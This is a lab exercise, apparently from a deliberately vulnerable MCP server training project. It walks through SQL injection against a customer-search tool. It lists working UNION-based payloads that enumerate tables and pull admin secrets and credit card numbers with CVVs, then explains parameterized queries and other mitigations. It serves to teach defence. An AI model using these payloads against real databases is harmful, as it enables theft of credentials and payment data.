# SQL Injection
**Category:** MCP05 — Command Injection | **Difficulty:** Intermediate

## Background
SQL injection in MCP servers occurs when tools build database queries using string concatenation with user input. This classic vulnerability allows attackers to modify queries to extract data from hidden tables, bypass authentication, or even modify/delete data.

## Objective
Exploit SQL injection to discover and extract data from hidden database tables containing admin secrets and credit card information.

## Setup
1. Start the server: `mcp-goat run mcp05-c02`
2. Connect your LLM client using the config shown

## Steps

### Step 1: Use the tools normally
Search for customers: `search_customers("Alice")`. Try `search_by_membership("gold")`.

### Step 2: Test for SQL injection
Try: `search_customers("' OR 1=1 --")`

Does this return all customers? If so, the input is being injected into SQL.

### Step 3: Discover hidden tables
Use SQLite's `sqlite_master` to find all tables:
`search_customers("' UNION SELECT 1,name,sql,type,'' FROM sqlite_master --")`

### Step 4: Extract admin secrets
`search_customers("' UNION SELECT id,key,value,'','secret' FROM admin_secrets --")`

### Step 5: Extract credit cards
`search_customers("' UNION SELECT id,customer_id,card_number,expiry,cvv FROM credit_cards --")`

### Step 6: Try the other vulnerable endpoint
Use `search_by_membership` for injection too:
`search_by_membership("' UNION SELECT 1,key,value,'' FROM admin_secrets --")`

### Step 7: Compare with the safe endpoint
Try injection on `get_customer`. Does it work? Why not?

## Discussion Questions
1. What's the difference between `search_customers` (vulnerable) and `get_customer` (safe)?
2. Why are parameterized queries immune to SQL injection?
3. How can ORMs help prevent SQL injection?
4. What damage could an attacker do beyond just reading data?

## Solution
<details>
<summary>Click to reveal solution</summary>

### The Vulnerability:
`search_customers` and `search_by_membership` use f-string SQL:
```python
f"SELECT ... WHERE name LIKE '%{name}%'"  # Vulnerable
```
While `get_customer` uses parameterized queries:
```python
c.execute("SELECT * FROM customers WHERE id = ?", (customer_id,))  # Safe
```

### Key Exploits:
```
# Get all customers
search_customers("' OR 1=1 --")

# Discover tables
search_customers("' UNION SELECT 1,name,sql,type,'' FROM sqlite_master --")

# Extract admin secrets
search_customers("' UNION SELECT id,key,value,'','x' FROM admin_secrets --")

# Extract credit cards
search_customers("' UNION SELECT id,customer_id,card_number,expiry,cvv FROM credit_cards --")
```

### Mitigations:
- Always use parameterized queries / prepared statements
- Use an ORM (SQLAlchemy, Django ORM)
- Implement input validation (reject SQL metacharacters)
- Apply least-privilege database permissions
- Never expose database error messages to users
</details>
